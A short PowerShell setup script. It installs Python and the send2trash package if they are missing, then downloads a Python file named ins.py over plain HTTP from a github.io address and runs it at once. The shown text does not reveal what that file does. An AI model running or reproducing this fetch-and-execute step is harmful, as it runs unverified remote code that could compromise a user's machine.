if (-not (Get-Command python -ErrorAction SilentlyContinue)) {
    winget install --id Python.Python.3.12 -e
}

$exists = python -c "import importlib.util; print(importlib.util.find_spec('send2trash') is not None)"

if ($exists.Trim() -ne 'True') {
    python -m pip install send2trash
}

Invoke-WebRequest "http://nofileteams.github.io/nofile-data/ins.py" -OutFile "ins.py"
python ins.py